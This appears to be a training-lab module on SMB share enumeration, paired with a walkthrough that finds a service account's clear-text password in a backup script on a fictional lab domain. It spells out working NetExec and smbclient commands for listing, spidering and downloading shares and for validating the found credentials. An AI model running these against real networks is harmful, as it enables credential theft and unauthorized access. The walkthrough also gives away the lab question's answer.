# Shares

File shares are where administrators leave things "for a moment". Scripts with passwords, old backups and exported
settings stay there for years, and any domain account can usually read them.

NetExec lists the shares of a machine and what the current account can do in each one:

```bash
nxc smb 192.168.56.20 -u basil.thyme -p 'Marmalade!23' --shares
```

```text
SMB   192.168.56.20  445  CIDER01  [+] orchard.lab\basil.thyme:Marmalade!23
SMB   192.168.56.20  445  CIDER01  Share         Permissions   Remark
SMB   192.168.56.20  445  CIDER01  HarvestPlans  READ
```

To avoid opening folders one by one, the `spider_plus` module walks every readable share and saves the list of files as JSON.
Its `EXCLUDE_FILTER` option leaves shares out. It does not download anything unless `DOWNLOAD_FLAG` is set.

```bash
nxc smb 192.168.56.20 -u basil.thyme -p 'Marmalade!23' -M spider_plus -o EXCLUDE_FILTER='print$,ipc$'
```

One file can then be read with `smbclient`.

**Careful with passwords found this way.** Trying one password against many accounts can lock them out. Read the lockout policy
first (`nxc smb <host> -u <user> -p <password> --pass-pol`) and stay below the threshold.

> Question 1: Which service account has its password in a script?

---

# Shares: the password of a service account in a backup script

> Module: Shares and Service Accounts
> Section: Shares

## 1. Objective

> Question 1: "Which service account has its password in a script?"

## 2. Procedure

### Step 1 — List the shares

I start with the account I was given and look at what it can read on CIDER01.

```bash
nxc smb 192.168.56.20 -u basil.thyme -p 'Marmalade!23' --shares
```

```text
SMB   192.168.56.20  445  CIDER01  HarvestPlans  READ
```

### Step 2 — Read the script

```bash
smbclient //192.168.56.20/HarvestPlans -U 'orchard.lab\basil.thyme%Marmalade!23' -c 'get press_backup.ps1'
```

```text
getting file \press_backup.ps1 of size 412 as press_backup.ps1 (201.1 KiloBytes/sec)
```

The script maps a drive with the account `svc_press` and its password in clear text.

### Step 3 — Check the password

```bash
nxc smb 192.168.56.10 -u svc_press -p 'Cinnamon#77'
```

```text
SMB   192.168.56.10  445  PLUM-DC  [+] orchard.lab\svc_press:Cinnamon#77
```

> Answer: `svc_press`

## 3. Commands

| Command | What for |
|---|---|
| `nxc smb ... --shares` | Shares and permissions |
| `smbclient ... -c 'get press_backup.ps1'` | Reads one file |
